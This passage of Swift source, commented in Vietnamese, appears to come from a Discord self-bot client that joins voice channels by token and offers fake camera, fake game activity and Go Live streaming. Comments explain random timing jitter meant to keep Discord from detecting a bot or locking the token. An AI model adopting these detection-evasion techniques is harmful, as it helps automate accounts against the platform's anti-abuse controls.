                if postCloseCode == 4004 || (4010...4014).contains(postCloseCode) {
                    self.handleFatalGatewayClose(code: postCloseCode)
                    return
                }
                if !Task.isCancelled && !self.isManuallyStopped && !self.isFatalAuthRejected && self.wsTask === ws {
                    let waitSec = Double.random(in: 3.5...5.8)
                    self.log("Gateway ngắt kết nối (\(error.localizedDescription)) — tự nối lại sau \(String(format: "%.1fs", waitSec))...")
                    DispatchQueue.main.async {
                        self.isConnected = false
                        self.isJoined = false
                        self.isVoiceUDPReady = false
                    }
                    self.scheduleMainGatewayReconnect(delaySec: waitSec)
                }
            }
        }
    }

    private func handleGatewayMessage(_ text: String) async {
        guard let data = text.data(using: .utf8),
              let json = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
              let op = json["op"] as? Int else { return }

        if let seq = json["s"] as? Int {
            self.gatewaySeq = seq
        }

        switch op {
        case 10: // Hello
            if let d = json["d"] as? [String: Any],
               let interval = (d["heartbeat_interval"] as? Int) ?? (d["heartbeat_interval"] as? NSNumber)?.intValue {
                startHeartbeat(intervalMs: interval)
                if let sid = self.gatewaySessionId, !sid.isEmpty, let seq = self.gatewaySeq {
                    sendResume(sessionId: sid, seq: seq)
                } else {
                    sendIdentify()
                }
            }
        case 11: // Heartbeat ACK
            break
        case 0: // Dispatch
            let event = json["t"] as? String
            if event == "READY" {
                if let d = json["d"] as? [String: Any] {
                    if let sid = d["session_id"] as? String, !sid.isEmpty {
                        self.gatewaySessionId = sid
                    }
                    if let user = d["user"] as? [String: Any] {
                        if let uid = user["id"] as? String, !uid.isEmpty {
                            self.userId = uid
                        }
                        let pt = (user["premium_type"] as? Int)
                            ?? (user["premium_type"] as? NSNumber)?.intValue
                            ?? 0
                        let prof = DiscordStreamProfile.forPremiumType(pt)
                        DispatchQueue.main.async {
                            self.premiumType = pt
                            self.streamProfile = prof
                        }
                        if enableVideoCapabilities {
                            log("💎 Premium=\(DiscordStreamProfile.premiumName(pt)) → \(prof.label)")
                        }
                    }
                    // Tự động tìm Guild ID ngay trong gói READY (d.guilds -> channels) để không cần gọi REST GET /channels/{id} trước khi vào Voice!
                    if (self.currentGuildId == nil || self.currentGuildId!.isEmpty),
                       let targetCid = self.currentChannelId, !targetCid.isEmpty,
                       let readyGuilds = d["guilds"] as? [[String: Any]] {
                        for g in readyGuilds {
                            guard let gid = g["id"] as? String, !gid.isEmpty else { continue }
                            if let chans = g["channels"] as? [[String: Any]],
                               chans.contains(where: { ($0["id"] as? String) == targetCid }) {
                                self.currentGuildId = gid
                                self.onResolvedGuildId?(gid)
                                break
                            }
                        }
                    }
                }
                DispatchQueue.main.async { self.isConnected = true }
                log("Đã kết nối Gateway! Đang chuẩn bị vào Voice Channel...")
                // Chờ nhịp tự nhiên 0.8–1.35s sau READY rồi mới gửi Op 4 vào phòng (không bắn 0ms gây Discord nghi ngờ bot!)
                voiceJoinDelayTask?.cancel()
                voiceJoinDelayTask = Task { [weak self] in
                    let waitNs = UInt64(Double.random(in: 0.80...1.35) * 1_000_000_000)
                    try? await Task.sleep(nanoseconds: waitNs)
                    guard let self = self, !Task.isCancelled, !self.isManuallyStopped, !self.isFatalAuthRejected else { return }
                    if (self.currentGuildId == nil || self.currentGuildId!.isEmpty),
                       let cid = self.currentChannelId, !cid.isEmpty {
                        if let resolved = await fetchGuildIdForChannel(token: self.token, channelId: cid, scope: self.scope), !resolved.isEmpty {
                            self.currentGuildId = resolved
                            self.onResolvedGuildId?(resolved)
                        } else {
                            self.log("❌ Không tìm thấy Server của phòng \(cid) (kiểm tra Token đã vào Server chưa).")
                            return
                        }
                    }
                    guard !Task.isCancelled, !self.isManuallyStopped, !self.isFatalAuthRejected else { return }
                    self.sendVoiceStateUpdate()
                }
            } else if event == "RESUMED" {
                DispatchQueue.main.async { self.isConnected = true }
                log("Đã khôi phục phiên Gateway (RESUMED)!")
                if !isVoiceUDPReady {
                    voiceJoinDelayTask?.cancel()
                    voiceJoinDelayTask = Task { [weak self] in
                        let waitNs = UInt64(Double.random(in: 0.65...1.15) * 1_000_000_000)
                        try? await Task.sleep(nanoseconds: waitNs)
                        guard let self = self, !Task.isCancelled, !self.isManuallyStopped, !self.isFatalAuthRejected else { return }
                        self.sendVoiceStateUpdate()
                    }
                }
            } else if event == "VOICE_STATE_UPDATE" {
                if let d = json["d"] as? [String: Any],
                   let uid = d["user_id"] as? String {
                    if (self.userId.isEmpty || self.userId == "0") { self.userId = uid }
                    if uid == self.userId {
                        if let cid = d["channel_id"] as? String, cid == currentChannelId {
                            if let sid = d["session_id"] as? String, !sid.isEmpty {
                                self.voiceSessionId = sid
                                log("Đã vào phòng Voice (Session: \(sid.prefix(8))...)! Đang chờ Voice Server...")
                            } else {
                                log("Đã vào phòng Voice! Đang kết nối máy chủ âm thanh...")
                            }
                            DispatchQueue.main.async { self.isJoined = true }
                            tryConnectVoiceGateway()
                        } else if d["channel_id"] == nil || d["channel_id"] is NSNull {
                            self.voiceSessionId = nil
                            DispatchQueue.main.async {
                                self.isJoined = false
                                self.isVoiceUDPReady = false
                                self.isFakeCamActive = false
                                self.isGoLiveActive = false
                            }
                        }
                    }
                }
            } else if event == "VOICE_SERVER_UPDATE" {
                if let d = json["d"] as? [String: Any],
                   let token = d["token"] as? String,
                   let endpoint = d["endpoint"] as? String, !endpoint.isEmpty {
                    let gid = d["guild_id"] as? String
                    if let curGid = self.currentGuildId, let evGid = gid, !evGid.isEmpty, evGid != curGid {
                        return
                    }
                    self.voiceToken = token
                    self.voiceEndpoint = endpoint
                    if let evGid = gid, !evGid.isEmpty {
                        self.currentGuildId = evGid
                    }
                    log("Đã nhận Voice Server: \(endpoint)")
                    tryConnectVoiceGateway()
                }
            } else if event == "STREAM_CREATE" {
                if let d = json["d"] as? [String: Any],
                   let streamKey = d["stream_key"] as? String,
                   let rtcServerId = d["rtc_server_id"] as? String {
                    let expectedKey = makeStreamKey()
                    if streamKey == expectedKey {
                        self.pendingStreamKey = streamKey
                        self.pendingStreamServerId = rtcServerId
                        log("📺 Nhận STREAM_CREATE (RTC Server: \(rtcServerId))")
                        tryConnectStreamMediaSession()
                    }
                }
            } else if event == "STREAM_SERVER_UPDATE" {
                if let d = json["d"] as? [String: Any],
                   let streamKey = d["stream_key"] as? String,
                   let token = d["token"] as? String,
                   let endpoint = d["endpoint"] as? String, !endpoint.isEmpty {
                    let expectedKey = makeStreamKey()
                    if streamKey == expectedKey {
                        self.pendingStreamKey = streamKey
                        self.pendingStreamToken = token
                        self.pendingStreamEndpoint = endpoint
                        log("📺 Nhận STREAM_SERVER_UPDATE: \(endpoint)")
                        tryConnectStreamMediaSession()
                    }
                }
            }
        case 7: // Reconnect từ Discord
            if !isManuallyStopped {
                log("Gateway yêu cầu chuyển node (Op 7) — đang tự RESUME...")
                scheduleMainGatewayReconnect(delaySec: 2.0)
            }
        case 9: // Invalid Session từ Discord (bắt buộc chờ 1-5s trước khi IDENTIFY lại để không bị khóa Token!)
            let resumable = (json["d"] as? Bool) ?? false
            if !resumable {
                self.gatewaySessionId = nil
                self.gatewaySeq = nil
            }
            if !isManuallyStopped {
                let waitSec = Double.random(in: 3.2...5.5)
                log("Gateway làm mới phiên (Op 9) — chờ \(String(format: "%.1fs", waitSec)) an toàn...")
                scheduleMainGatewayReconnect(delaySec: waitSec)
            }
        default:
            break
        }
    }

    private func startHeartbeat(intervalMs: Int) {
        heartbeatTask?.cancel()
        let intervalSec = max(5.0, Double(intervalMs) / 1000.0)
        heartbeatTask = Task { [weak self] in
            let initialJitter = intervalSec * Double.random(in: 0.25...0.85)
            try? await Task.sleep(nanoseconds: UInt64(initialJitter * 1_000_000_000))
            while !Task.isCancelled {
                guard let self = self, let ws = self.wsTask else { break }
                let start = Date()
                let seqStr = self.gatewaySeq.map { String($0) } ?? "null"
                let hb = "{\"op\":1,\"d\":\(seqStr)}"
                try? await ws.send(.string(hb))
                let ping = Int(Date().timeIntervalSince(start) * 1000)
                DispatchQueue.main.async {
                    self.pingMs = max(15, ping)
                }
                try? await Task.sleep(nanoseconds: UInt64(intervalSec * 1_000_000_000))
            }
        }
    }

    private func sendResume(sessionId: String, seq: Int) {
        guard let ws = wsTask else { return }
        let payload: [String: Any] = [
            "op": 6,
            "d": [
                "token": token,
                "session_id": sessionId,
                "seq": seq
            ]
        ]
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let str = String(data: data, encoding: .utf8) {
            Task { try? await ws.send(.string(str)) }
        }
    }

    private func sendIdentify() {
        guard let ws = wsTask else { return }
        let acts: [[String: Any]] = customGameActivity.map { [$0] } ?? []
        guard let payload = RemoteFeatureVault.shared.gatewayIdentifyPayload(scope: scope, token: token, activities: acts) else { return }
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let str = String(data: data, encoding: .utf8) {
            Task { try? await ws.send(.string(str)) }
        }
    }

    func setCustomGameActivity(_ activity: [String: Any]?) {
        self.customGameActivity = activity
        DispatchQueue.main.async {
            self.isFakeGameActive = (activity != nil)
        }
        sendPresenceUpdate()
    }

    private func sendPresenceUpdate() {
        guard let ws = wsTask else { return }
        let acts: [[String: Any]] = customGameActivity.map { [$0] } ?? []
        let payload: [String: Any] = [
            "op": 3,
            "d": [
                "since": 0,
                "activities": acts,
                "status": "online",
                "afk": false
            ]
        ]
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let str = String(data: data, encoding: .utf8) {
            Task { try? await ws.send(.string(str)) }
        }
    }

    func sendVoiceStateUpdate() {
        guard let ws = wsTask, let gid = currentGuildId, !gid.isEmpty else { return }
        let cid: Any = currentChannelId ?? NSNull()
        var body: [String: Any] = [
            "guild_id": gid,
            "channel_id": cid,
            "self_mute": selfMute,
            "self_deaf": selfDeaf,
            "self_video": selfVideo
        ]
        if currentChannelId != nil {
            body["flags"] = 2
        }
        let payload: [String: Any] = [
            "op": 4,
            "d": body
        ]
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let str = String(data: data, encoding: .utf8) {
            Task { try? await ws.send(.string(str)) }
        }
    }

    func updateToggles(mute: Bool, deaf: Bool, video: Bool) {
        self.selfMute = mute
        self.selfDeaf = deaf
        self.selfVideo = video
        sendVoiceStateUpdate()
    }

    private func tryConnectVoiceGateway() {
        // Phải có đủ cả voiceSessionId (từ VOICE_STATE_UPDATE) và voiceToken + voiceEndpoint (từ VOICE_SERVER_UPDATE)
        guard let sid = voiceSessionId, !sid.isEmpty,
              let vtok = voiceToken, !vtok.isEmpty,
              let ep = voiceEndpoint, !ep.isEmpty,
              let gid = currentGuildId, !gid.isEmpty else { return }

        // Chống race condition: không hủy kết nối đang bắt tay nếu token & session không đổi
        if isVoiceConnecting && activeVoiceToken == vtok && activeVoiceSessionId == sid {
            return
        }
        if isVoiceUDPReady && activeVoiceToken == vtok && activeVoiceSessionId == sid {
            return
        }

        isVoiceConnecting = true
        activeVoiceToken = vtok
        activeVoiceSessionId = sid
        voiceSeq = -1
        transportNonce.reset()
        hasLoggedAudioStart = false
        hasLoggedDaveReady = false
        hasLoggedCamVideoStart = false
        hasLoggedCamDaveErr = false
        hasSentVoiceIdentify = false
        hasSentSelectProtocol = false
        daveSession?.destroy()
        daveSession = nil
        pendingExternalSenderData = nil
        useXChaCha20Mode = false

        let normalizedEp = cleanVoiceEndpoint(ep)
        let vUrls = RemoteFeatureVault.shared.voiceWebSocketURLCandidates(scope: scope, rawEndpoint: normalizedEp)
        guard let primaryUrl = vUrls.first else {
            log("Lỗi: Voice Endpoint không hợp lệ hoặc chưa xác thực chức năng (\(ep))")
            isVoiceConnecting = false
            return
        }

        voiceWs?.close()
        voiceWs = nil
        voiceListenTask?.cancel()
        voiceHeartbeatTask?.cancel()
        udpKeepAliveTask?.cancel()
        webrtcMonitorTask?.cancel()
        webrtcMonitorTask = nil
        webrtcClient?.close()
        webrtcClient = nil

        let wsHeaders = RemoteFeatureVault.shared.webSocketHandshakeHeaders(scope: scope)
        let vWs = DiscordVoiceWebSocket(urls: vUrls, headers: wsHeaders)
        self.voiceWs = vWs
        vWs.connect()
        log("Đang bắt tay Voice Gateway v8 (DAVE E2EE): \(primaryUrl.absoluteString)...")

        voiceListenTask = Task { [weak self, weak vWs] in
            guard let self = self, let activeWs = vWs else { return }
            for await ev in activeWs.events {
                if Task.isCancelled || self.isManuallyStopped || self.voiceWs !== activeWs { break }
                switch ev {
                case .text(let s):
                    self.voiceEndpointRetryCount = 0
                    await self.handleVoiceMessage(s, guildId: gid, sessionId: sid, voiceToken: vtok)
                case .binary(let d):
                    await self.handleVoiceBinaryMessage(d)
                case .info(let msg):
                    self.log(msg)
                case .closed(let code, let reason):
                    if !self.isManuallyStopped && self.voiceWs === activeWs {
                        self.isVoiceConnecting = false
                        DispatchQueue.main.async { self.isVoiceUDPReady = false }
                        self.log("Voice WebSocket đóng [Mã \(code)]: \(reason) — đang tự nối lại...")
                        let needFresh = (code == 4006 || code == 4009 || code == 4014 || code == 4015)
                        self.scheduleVoiceChannelRejoin(delaySec: 1.0, forceFreshVoiceServer: needFresh)
                    }
                    return
                case .failed(let errMsg):
                    if !self.isManuallyStopped && self.voiceWs === activeWs {
                        self.isVoiceConnecting = false
                        DispatchQueue.main.async { self.isVoiceUDPReady = false }
                        self.log("Voice Gateway WS ngắt (\(errMsg) | ep=\(ep)) — đang tự vào lại phòng...")
                        self.scheduleVoiceChannelRejoin(delaySec: 1.0, forceFreshVoiceServer: true)
                    }
                    return
                }
            }
        }
    }

    private func sendVoiceJSON(_ payload: [String: Any]) async {
        guard let ws = voiceWs else { return }
        if let data = try? JSONSerialization.data(withJSONObject: payload),
           let str = String(data: data, encoding: .utf8) {
            ws.sendText(str)
        }
    }

    private func sendVoiceBinary(op: UInt8, payload: Data) async {
        guard let ws = voiceWs else { return }
        var frame = Data([op])
        frame.append(payload)
        ws.sendBinary(frame)
    }

    private func handleVoiceMessage(_ text: String, guildId: String, sessionId: String, voiceToken: String) async {
        guard let data = text.data(using: .utf8),
              let json = try? JSONSerialization.jsonObject(with: data) as? [String: Any],
              let op = json["op"] as? Int else { return }

        if let seq = json["seq"] as? Int {
            self.voiceSeq = seq
        }

        switch op {
        case 8: // Hello
            if let d = json["d"] as? [String: Any] {
                let interval: Double = (d["heartbeat_interval"] as? Double)
                    ?? (d["heartbeat_interval"] as? Int).map { Double($0) }
                    ?? ((d["heartbeat_interval"] as? NSNumber)?.doubleValue)
                    ?? 13750.0
                startVoiceHeartbeat(intervalMs: interval)
                if !hasSentVoiceIdentify {
                    hasSentVoiceIdentify = true
                    log("Nhận Voice Hello (HB: \(Int(interval))ms). Đang gửi Identify v8 (DAVE v\(DaveE2EESession.maxProtocolVersion))...")
                    await sendVoiceIdentify(guildId: guildId, sessionId: sessionId, token: voiceToken)
                }
            }
        case 2: // Ready
            if let d = json["d"] as? [String: Any] {
                self.isVoiceConnecting = false
                if let ssrcVal = (d["ssrc"] as? Int) ?? (d["ssrc"] as? NSNumber)?.intValue {
                    self.ssrc = ssrcVal
                }
                if enableVideoCapabilities {
                    if let streams = d["streams"] as? [[String: Any]], let first = streams.first {
                        self.videoSsrc = (first["ssrc"] as? Int) ?? (first["ssrc"] as? NSNumber)?.intValue ?? (self.ssrc + 1)
                        self.rtxSsrc = (first["rtx_ssrc"] as? Int) ?? (first["rtx_ssrc"] as? NSNumber)?.intValue ?? (self.ssrc + 2)
                    } else {
                        self.videoSsrc = self.ssrc + 1
                        self.rtxSsrc = self.ssrc + 2
                    }
                    self.camVideoPacketizer.configure(ssrc: UInt32(truncatingIfNeeded: self.videoSsrc))
                    await sendVoiceJSON([
                        "op": 12,
                        "d": ["audio_ssrc": self.ssrc, "video_ssrc": 0, "rtx_ssrc": 0, "streams": []]
                    ])
                    log("Voice Ready (WebRTC)! SSRC=\(self.ssrc), VideoSSRC=\(self.videoSsrc), RTX=\(self.rtxSsrc) -> Đang gửi SDP Offer...")
                    await startVoiceWebRtcOffer()
                } else {
                    let ip = d["ip"] as? String ?? ""
                    let port = (d["port"] as? Int) ?? (d["port"] as? NSNumber)?.intValue ?? 0
                    let modes = d["modes"] as? [String] ?? []
                    let vCfg = RemoteFeatureVault.shared.voiceConfig(scope: scope)
                    let aesMode = vCfg?.aead_aes ?? ""
                    let xchachaMode = vCfg?.aead_xchacha ?? ""
                    if !aesMode.isEmpty, modes.contains(aesMode) {
                        self.encryptionMode = aesMode
                        self.useXChaCha20Mode = false
                    } else if !xchachaMode.isEmpty, modes.contains(xchachaMode) {
                        self.encryptionMode = xchachaMode
                        self.useXChaCha20Mode = true
                    } else {
                        self.encryptionMode = aesMode
                        self.useXChaCha20Mode = false
                    }
                    log("Voice Ready! SSRC: \(self.ssrc), UDP: \(ip):\(port), Mode: \(self.encryptionMode)")
                    startVoiceUDP(ip: ip, port: port)
                }
            }
        case 4: // Session Description
            if let d = json["d"] as? [String: Any] {
                let daveVer = (d["dave_protocol_version"] as? Int)
                    ?? ((d["dave_protocol_version"] as? NSNumber)?.intValue)
                    ?? 0
                if (self.userId.isEmpty || self.userId == "0"), let ext = extractUserId(from: self.token) {
                    self.userId = ext
                }
                let uid64 = UInt64(self.userId) ?? 0
                let cid64 = UInt64(self.currentChannelId ?? "") ?? 0

                self.daveSession?.destroy()
                if uid64 > 0 && cid64 > 0 {
                    let dave = DaveE2EESession(protocolVersion: UInt16(daveVer), userId: uid64, channelId: cid64)
                    if let pendingExt = self.pendingExternalSenderData {
                        _ = dave.setExternalSender(pendingExt)
                        self.pendingExternalSenderData = nil
                    }
                    self.daveSession = dave
                    if let kp = dave.reinit() {
                        await sendVoiceBinary(op: 26, payload: kp)
                        log("🔐 Khởi tạo DAVE E2EE v\(daveVer): Đã gửi MLS KeyPackage (\(kp.count)B)")
                    }
                } else {
                    self.daveSession = nil
                }

                let vCodec = d["video_codec"] as? String ?? "-"

                if self.enableVideoCapabilities, let answerSdp = d["sdp"] as? String, !answerSdp.isEmpty, let rtc = self.webrtcClient {
                    if rtc.setDiscordAnswer(answerSdp) {
                        log("🌐 Nhận Voice WebRTC Answer (V:\(vCodec)) -> Đang bắt tay ICE + DTLS-SRTP...")
                        startVoiceWebRtcMonitor(vCodec: vCodec, daveVer: daveVer)
                    } else {
                        log("❌ Không parse được Voice WebRTC SDP Answer")
                    }
                } else {
                    let mode = d["mode"] as? String ?? self.encryptionMode
                    self.encryptionMode = mode
                    let xchachaName = RemoteFeatureVault.shared.voiceConfig(scope: scope)?.aead_xchacha ?? ""
                    self.useXChaCha20Mode = (!xchachaName.isEmpty && mode == xchachaName) || mode.lowercased().contains("xchacha")
                    if let keyArr = d["secret_key"] as? [Int] {
                        self.secretKey = Data(keyArr.map { UInt8($0 & 0xFF) })
                    } else if let keyArr = d["secret_key"] as? [UInt8] {
                        self.secretKey = Data(keyArr)
                    } else if let keyArr = d["secret_key"] as? [NSNumber] {
                        self.secretKey = Data(keyArr.map { UInt8($0.intValue & 0xFF) })
                    }

                    self.voiceRejoinAttemptCount = 0
                    await MainActor.run {
                        self.isVoiceUDPReady = true
                        self.isJoined = true
                    }
                    log("✅ Kênh thoại sẵn sàng (\(mode) | V:\(vCodec) | DAVE v\(daveVer))!")
                    if self.isSpeaking {
                        self.primeSpeakingChannel()
                    }
                    if let camProf = self.desiredFakeCamProfile {
                        await self.applyFakeCamOnVoice(enabled: true, profile: camProf)
                    }
                    if let streamProf = self.desiredGoLiveProfile {
                        self.startGoLive(profile: streamProf)
                    }
                    self.onVoiceUDPReady?()
                    self.onRequestCamKeyFrame?()
                }
            }
        case 6: // Heartbeat ACK
            break
        case 9: // Resumed
            log("Voice Gateway đã hồi phục phiên (Resumed).")
        case 11, 13: // Clients Connect / Client Disconnect
            break
        case 15: // MEDIA_SINK_WANTS (người khác xem Cam -> ép gửi KeyFrame ngay!)
            self.onRequestCamKeyFrame?()
        case 21: // DAVE Prepare Transition
            if let d = json["d"] as? [String: Any],
               let tid = (d["transition_id"] as? Int) ?? (d["transition_id"] as? NSNumber)?.intValue,
               let ver = (d["protocol_version"] as? Int) ?? (d["protocol_version"] as? NSNumber)?.intValue,
               let dave = self.daveSession {
                let needReady = dave.prepareTransition(transitionId: UInt16(tid), protocolVersion: UInt16(ver))
                if needReady {
                    await sendVoiceJSON(["op": 23, "d": ["transition_id": tid]])
                }
            }
        case 22: // DAVE Execute Transition
            if let d = json["d"] as? [String: Any],
               let tid = (d["transition_id"] as? Int) ?? (d["transition_id"] as? NSNumber)?.intValue,
               let dave = self.daveSession {
                if dave.executeTransition(transitionId: UInt16(tid)) {
                    if dave.canEncrypt && !self.hasLoggedDaveReady {
                        self.hasLoggedDaveReady = true
                        log("🔐 DAVE E2EE đã kích hoạt hoàn tất (Transition #\(tid))!")
                        if self.isSpeaking {
                            self.primeSpeakingChannel()
                        }
                        self.onVoiceUDPReady?()
                    }
                    self.onRequestCamKeyFrame?()
                }
            }
        case 24: // DAVE Prepare Epoch
            if let d = json["d"] as? [String: Any],
               let epoch = (d["epoch"] as? Int) ?? (d["epoch"] as? NSNumber)?.intValue,
               let ver = (d["protocol_version"] as? Int) ?? (d["protocol_version"] as? NSNumber)?.intValue,
               epoch == 1 {
                if (self.userId.isEmpty || self.userId == "0"), let ext = extractUserId(from: self.token) {
                    self.userId = ext
                }
                if self.daveSession == nil, ver > 0, let uid64 = UInt64(self.userId), let cid64 = UInt64(self.currentChannelId ?? "") {
                    let dave = DaveE2EESession(protocolVersion: UInt16(ver), userId: uid64, channelId: cid64)
                    if let pendingExt = self.pendingExternalSenderData {
                        _ = dave.setExternalSender(pendingExt)
                        self.pendingExternalSenderData = nil
                    }
                    self.daveSession = dave
                } else if let pendingExt = self.pendingExternalSenderData, let dave = self.daveSession {
                    _ = dave.setExternalSender(pendingExt)
                    self.pendingExternalSenderData = nil
                }
                if let kp = self.daveSession?.reinit(protocolVersion: UInt16(ver)) {
                    await sendVoiceBinary(op: 26, payload: kp)
                    log("🔐 DAVE Epoch 1 (v\(ver)): Đã gửi MLS KeyPackage mới")
                }
            }
        default:
            break
        }
    }

    private func handleVoiceBinaryMessage(_ raw: Data) async {
        guard raw.count >= 3 else { return }
        let b = raw.startIndex
        let seq = (Int(raw[b]) << 8) | Int(raw[b + 1])
        self.voiceSeq = seq
        let op = raw[b + 2]
        let payload = Data(raw.dropFirst(3))

        // Quan trọng: Discord Voice Gateway v8 thường gửi Binary Op 25 (MLS External Sender) NGAY SAU Op 2 (Ready),
        // trước khi client nhận Op 4 (Session Description)! Nếu bỏ qua Op 25 khi daveSession == nil thì MLS sẽ lỗi mãi mãi -> mất tiếng hoàn toàn!
        if op == 25 && self.daveSession == nil {
            self.pendingExternalSenderData = payload
            log("🔐 DAVE: Đã nhận sớm MLS External Sender (\(payload.count)B) — giữ chờ Session Description")
            return
        }

        guard let dave = self.daveSession else { return }

        switch op {
        case 25: // MLS External Sender
            if dave.setExternalSender(payload) {
                self.pendingExternalSenderData = nil
                log("🔐 DAVE: Đã nhận MLS External Sender")
            }
        case 27: // MLS Proposals
            let res = dave.processProposals(payload: payload)
            if res.ok, let cw = res.commitWelcome {
                await sendVoiceBinary(op: 28, payload: cw)
            } else if !res.ok {
                log("⚠️ DAVE: Xử lý MLS Proposals (Op 27) chưa thành công — đợi đồng bộ lại")
            }
        case 29: // MLS Announce Commit Transition
            let res = dave.processCommit(payload: payload)
            if res.result == 1 {
                if res.transitionId != 0 {
                    await sendVoiceJSON(["op": 23, "d": ["transition_id": Int(res.transitionId)]])
                } else {
                    if dave.canEncrypt && !self.hasLoggedDaveReady {
                        self.hasLoggedDaveReady = true
                        log("🔐 DAVE E2EE đã kích hoạt hoàn tất (Commit #0)!")
                        if self.isSpeaking {
                            self.primeSpeakingChannel()
                        }
                        self.onVoiceUDPReady?()
                    }
                    self.onRequestCamKeyFrame?()
                }
            } else if res.result == -1 {
                log("⚠️ DAVE: Lỗi MLS Commit #\(res.transitionId) — đang gửi Op 31 đồng bộ lại KeyPackage")
                await sendVoiceJSON(["op": 31, "d": ["transition_id": Int(res.transitionId)]])
                if let kp = dave.reinit() {
                    await sendVoiceBinary(op: 26, payload: kp)
                }
            }
        case 30: // MLS Welcome
            let res = dave.processWelcome(payload: payload)
            if res.ok {
                if res.transitionId != 0 {
                    await sendVoiceJSON(["op": 23, "d": ["transition_id": Int(res.transitionId)]])
                } else {
                    if dave.canEncrypt && !self.hasLoggedDaveReady {
                        self.hasLoggedDaveReady = true
                        log("🔐 DAVE E2EE đã kích hoạt hoàn tất (Welcome #0)!")
                        if self.isSpeaking {
                            self.primeSpeakingChannel()
                        }
                        self.onVoiceUDPReady?()
                    }
                    self.onRequestCamKeyFrame?()
                }
            } else {
                log("⚠️ DAVE: Lỗi MLS Welcome #\(res.transitionId) — đang gửi Op 31 đồng bộ lại KeyPackage")
                await sendVoiceJSON(["op": 31, "d": ["transition_id": Int(res.transitionId)]])
                if let kp = dave.reinit() {
                    await sendVoiceBinary(op: 26, payload: kp)
                }
            }
        default:
            break
        }
    }

    private func fetchPublicIP() async -> String? {
        guard let raw = RemoteFeatureVault.shared.voiceConfig(scope: scope)?.ip_lookup_url,
              !raw.isEmpty,
              let url = URL(string: raw) else { return nil }
        var req = URLRequest(url: url)
        req.timeoutInterval = 3
        if let (data, _) = try? await URLSession.shared.data(for: req),
           let ip = String(data: data, encoding: .utf8)?.trimmingCharacters(in: .whitespacesAndNewlines),
           !ip.isEmpty {
            return ip
        }
        return nil
    }

    private func startUDPKeepAlive() {
        udpKeepAliveTask?.cancel()
        udpKeepAliveCounter = 0
        udpKeepAliveTask = Task.detached { [weak self] in
            while !Task.isCancelled {
                guard let self = self else { break }
                var buf = [UInt8](repeating: 0, count: 8)
                let c = self.udpKeepAliveCounter
                buf[0] = UInt8(c & 0xFF)
                buf[1] = UInt8((c >> 8) & 0xFF)
                buf[2] = UInt8((c >> 16) & 0xFF)
                buf[3] = UInt8((c >> 24) & 0xFF)
                self.udpKeepAliveCounter = c &+ 1
                self.udpClient.sendPacket(Data(buf))
                try? await Task.sleep(nanoseconds: 5_000_000_000)
            }
        }
    }

    private func startVoiceWebRtcOffer() async {
        guard !hasSentSelectProtocol else { return }
        hasSentSelectProtocol = true

        webrtcClient?.close()
        guard let rtc = DiscordWebRtcClient(
            audioSsrc: UInt32(truncatingIfNeeded: self.ssrc),
            videoSsrc: UInt32(truncatingIfNeeded: self.videoSsrc),
            rtxSsrc: UInt32(truncatingIfNeeded: self.rtxSsrc)
        ), let offerSdp = rtc.offerSdp else {
            log("❌ Không thể khởi tạo WebRTC transport cho Voice/Cam")
            return
        }
        self.webrtcClient = rtc

        let rtcConnId = UUID().uuidString.lowercased()
        await sendVoiceJSON([
            "op": 1,
            "d": [
                "protocol": "webrtc",
                "codecs": DiscordWebRtcClient.discordWebRtcCodecs(),
                "data": offerSdp,
                "sdp": offerSdp,
                "rtc_connection_id": rtcConnId
            ]
        ])
    }

    private func startVoiceWebRtcMonitor(vCodec: String, daveVer: Int) {
        webrtcMonitorTask?.cancel()
        webrtcMonitorTask = Task { [weak self] in
            guard let self = self else { return }
            var notifiedReady = false
            var waitedTicks = 0
            while !Task.isCancelled {
                guard let rtc = self.webrtcClient else { break }
                if !notifiedReady {
                    if rtc.isConnected {
                        notifiedReady = true
                        self.voiceRejoinAttemptCount = 0
                        await MainActor.run {
                            self.isVoiceUDPReady = true
                            self.isJoined = true
                        }
                        self.log("✅ Kênh thoại WebRTC DTLS-SRTP sẵn sàng (V:\(vCodec) | DAVE v\(daveVer))!")
                        if self.isSpeaking {
                            self.primeSpeakingChannel()
                        }
                        if let camProf = self.desiredFakeCamProfile {
                            await self.applyFakeCamOnVoice(enabled: true, profile: camProf)
                        }
                        if let streamProf = self.desiredGoLiveProfile {
                            self.startGoLive(profile: streamProf)
                        }
                        self.onVoiceUDPReady?()
                        self.onRequestCamKeyFrame?()
                    } else {
                        waitedTicks += 1
                        if waitedTicks == 125 { // ~10s
                            self.log("⚠️ Voice WebRTC ICE/DTLS chưa kết nối sau 10s (kiểm tra mạng/UDP)")
                        }
                    }
                }
                if notifiedReady && rtc.takeKeyframeRequest() {
                    self.onRequestCamKeyFrame?()
                }
                try? await Task.sleep(nanoseconds: 80_000_000)
            }
        }
    }

    private func startVoiceUDP(ip: String, port: Int) {
        log("Đang mở socket UDP tới \(ip):\(port)...")
        guard udpClient.connect(ip: ip, port: UInt16(port)) else {
            log("Lỗi khởi tạo UDP socket")
            return
        }

        Task.detached { [weak self] in
            guard let self = self else { return }
            var extIP = ""
            var extPort = port

            if let disc = self.udpClient.discoverIP(ssrc: UInt32(truncatingIfNeeded: self.ssrc)) {
                extIP = disc.ip
                extPort = Int(disc.port)
                self.log("Phát hiện UDP IP ngoại vi: \(extIP):\(extPort)")
            } else {
                if let pub = await self.fetchPublicIP() {
                    extIP = pub
                    self.log("Dùng Public IPv4 fallback: \(extIP):\(extPort)")
                } else if let resolved = resolveHostToIPv4(ip) {
                    extIP = resolved
                    self.log("Dùng Host IP trực tiếp: \(extIP):\(extPort)")
                } else {
                    extIP = ip
                }
            }

            self.startUDPKeepAlive()
            self.log("Gửi Select Protocol (\(self.encryptionMode)) tới Voice Gateway...")
            await self.sendSelectProtocol(ip: extIP, port: extPort)
        }
    }

    private func sendSelectProtocol(ip: String, port: Int) async {
        guard !hasSentSelectProtocol else { return }
        hasSentSelectProtocol = true
        var d: [String: Any] = [
            "protocol": "udp",
            "data": [
                "address": ip,
                "port": port,
                "mode": self.encryptionMode
            ]
        ]
        if enableVideoCapabilities {
            d["codecs"] = DiscordWebRtcClient.discordWebRtcCodecs(scope: scope)
        }
        await sendVoiceJSON(["op": 1, "d": d])
    }

    private func startVoiceHeartbeat(intervalMs: Double) {
        voiceHeartbeatTask?.cancel()
        let intervalSec = max(1.0, intervalMs / 1000.0)
